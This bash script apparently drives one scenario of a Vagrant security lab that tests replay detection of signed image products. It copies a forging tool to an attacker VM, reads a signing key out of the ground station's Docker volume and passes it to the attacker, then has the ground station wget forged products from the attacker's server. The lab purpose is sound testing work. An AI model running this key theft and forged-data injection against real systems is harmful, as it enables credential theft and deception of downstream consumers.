#!/usr/bin/env bash
# S3 orchestration (run from the host, lab up). The "cheap fake": a real OLD image re-sent as
# today's. No pixels are edited, so layer 2 sees nothing; only layer 1's replay memory can object.
#
#   & "C:\Program Files\Git\bin\bash.exe" run_s3.sh setup           # copy tool, reuse the stolen key
#   & "C:\Program Files\Git\bin\bash.exe" run_s3.sh mode exact      # byte-identical replay -> REPLAY_CONTENT
#   & "C:\Program Files\Git\bin\bash.exe" run_s3.sh mode recompress # near-duplicate -> slips through (attacker wins)
#   & "C:\Program Files\Git\bin\bash.exe" run_s3.sh mode pixel      # few pixels changed -> slips through
#   & "C:\Program Files\Git\bin\bash.exe" run_s3.sh cleanup
set -uo pipefail
LAB="$(cd "$(dirname "${BASH_SOURCE[0]}")/../.." && pwd)"
V="/c/Program Files/Vagrant/bin/vagrant"
IMG="nginx:1.27-alpine"
STATE="$LAB/scenarios/s3_cheap_fake/.last_id"
cd "$LAB" || exit 1
att () { timeout 120 "$V" ssh eo-attacker --no-tty -c "$1" </dev/null 2>/dev/null | tr -d '\r'; }
gnd () { timeout 120 "$V" ssh eo-ground  --no-tty -c "$1" </dev/null 2>/dev/null | tr -d '\r'; }
rcv () { timeout 120 "$V" ssh eo-receiver --no-tty -c "$1" </dev/null 2>/dev/null | tr -d '\r'; }

do_setup () {
  echo "copying cheapfake.py to attacker + installing deps"
  B=$(base64 -w0 scenarios/s3_cheap_fake/cheapfake.py)
  att "echo $B | base64 -d > /tmp/cheapfake.py && sudo apt-get install -y -q python3-cryptography >/dev/null 2>&1; python3 -c 'import PIL,numpy,cryptography;print(\"deps ok\")'"
  echo "ensuring the stolen key is present (reuse S2, else re-steal)"
  HAVE=$(att "test -f /tmp/stolen_key.pem && echo yes || echo no")
  if [ "$HAVE" != "yes" ]; then
    PEM=$(gnd "sudo docker run --rm -v eo-ground_keys:/k $IMG cat /k/signing_key.pem")
    B=$(printf '%s' "$PEM" | base64 -w0)
    att "echo $B | base64 -d > /tmp/stolen_key.pem && echo re-stolen"
  else
    echo "stolen key already on attacker"
  fi
}

do_mode () {
  M="${1:?mode required}"
  declare -A WANT=( [exact]="REJECTED (REPLAY_CONTENT)" [recompress]="ACCEPTED - attacker wins" [pixel]="ACCEPTED - attacker wins" )
  echo "=== S3 mode $M (expect: ${WANT[$M]})"
  ID=$(att "python3 /tmp/cheapfake.py --key /tmp/stolen_key.pem --mode $M --upstream http://192.168.56.10:8080 --out /tmp/cheapfake | tail -1")
  [ -z "$ID" ] && { echo "forge failed"; return 1; }
  echo "$ID" | tee -a "$STATE"
  echo "publishing $ID on the distribution server (attacker serves, ground pulls)"
  att "pkill -f '^python3 -m http.server 8091' 2>/dev/null; setsid nohup python3 -m http.server 8091 --directory /tmp/cheapfake </dev/null >/tmp/serve3.log 2>&1 & sleep 2; echo serving"
  gnd "sudo docker run --rm -v eo-ground_dist:/d $IMG sh -c 'cd /d/products && for e in png manifest.json manifest.sig; do wget -q -O $ID.\$e.part http://192.168.56.66:8091/$ID.\$e && mv $ID.\$e.part $ID.\$e; done; ls $ID.* | wc -l'"
  att "pkill -f '^python3 -m http.server 8091' 2>/dev/null; echo stopped_serving"
  echo "waiting ~35s for the receiver to assess $ID ..."; sleep 35
  echo "--- receiver verdict:"
  rcv "sudo journalctl -u eo-receiver -o cat --no-pager -n 300 | grep -F '$ID' | tail -3"
}

case "${1:-}" in
  setup) do_setup;;
  mode)  do_mode "${2:-}";;
  cleanup)
    for ID in $(cat "$STATE" 2>/dev/null); do
      gnd "sudo docker run --rm -v eo-ground_dist:/d $IMG sh -c 'rm -f /d/products/$ID.*'"
    done
    att "rm -rf /tmp/cheapfake /tmp/cheapfake.py 2>/dev/null; echo cleaned"
    rm -f "$STATE";;
  *) echo "usage: bash run_s3.sh {setup | mode <exact|recompress|pixel> | cleanup}";;
esac
